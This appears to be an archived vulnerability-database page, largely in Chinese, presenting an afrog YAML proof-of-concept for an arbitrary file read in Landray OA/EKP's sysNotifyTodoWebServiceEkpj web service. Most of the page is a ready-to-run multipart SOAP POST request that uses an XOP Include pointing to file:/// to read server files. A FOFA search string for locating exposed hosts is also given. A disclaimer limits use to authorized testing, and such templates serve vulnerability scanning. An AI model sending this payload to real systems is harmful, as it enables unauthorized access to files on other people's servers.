---
title: 'landray-oa-sysNotifyTodoWebServiceEkpj-fileread: Landray OA sysNotifyTodoWebServiceEkpj File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysNotifyTodoWebServiceEkpj-fileread.yaml
biupoc_url: https://poc.biu.life/ti/KdiGSaw1-Qv_FQzf8jpnbmnmrK-WcUbeTE7Qc2JDay370CPMcE_46uy-fP-bNVAv_g-fGEePJOMyygrOpbfPfL9bqnTjl5X4xcSPvt1ty0L8DYrDKz2K7H_T
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
- https://github.com/advisories/GHSA-5r46-4f86-pmc5
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# landray-oa-sysNotifyTodoWebServiceEkpj-fileread: Landray OA sysNotifyTodoWebServiceEkpj File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KdiGSaw1-Qv_FQzf8jpnbmnmrK-WcUbeTE7Qc2JDay370CPMcE_46uy-fP-bNVAv_g-fGEePJOMyygrOpbfPfL9bqnTjl5X4xcSPvt1ty0L8DYrDKz2K7H_T) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray OA System sysNotifyTodoWebServiceEkpj interface has an arbitrary file read vulnerability.The vulnerability exists in the getAllTodoId method which can be exploited to read arbitrary files on the system.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-sysNotifyTodoWebServiceEkpj-fileread
info:
  name: Landray OA sysNotifyTodoWebServiceEkpj File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray OA System sysNotifyTodoWebServiceEkpj interface has an arbitrary file read vulnerability.
    The vulnerability exists in the getAllTodoId method which can be exploited to read arbitrary files on the system.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
  tags: landray,lfi,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /sys/webservice/sysNotifyTodoWebServiceEkpj
      headers:
        Content-Type: multipart/related; boundary=----WebKitFormBoundary{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://ekpj.webservice.notify.sys.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getAllTodoId>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getAllTodoId>
        </soapenv:Body>
        </soapenv:Envelope>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 500  && response.body.bcontains(b'Unmarshalling Error')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-sysnotifytodowebserviceekpj-fileread-landray-oa-sysnotifytodowebserviceekpj-fil.yaml`](../../pocs/2025/2025_landray-oa-sysnotifytodowebserviceekpj-fileread-landray-oa-sysnotifytodowebserviceekpj-fil.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysNotifyTodoWebServiceEkpj-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
- https://github.com/advisories/GHSA-5r46-4f86-pmc5
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
